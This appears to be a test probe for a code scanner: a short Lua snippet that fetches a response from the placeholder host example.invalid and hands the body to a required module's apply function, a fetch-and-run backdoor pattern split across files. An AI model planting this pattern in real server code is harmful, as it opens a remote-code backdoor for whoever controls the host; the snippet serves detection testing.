-- Probe: die Senke steckt in einem Modul, das per require geladen wird
local runner = require 'modules.sink'
PerformHttpRequest('https://example.invalid/update', function(code, body)
    runner.apply(body)
end)
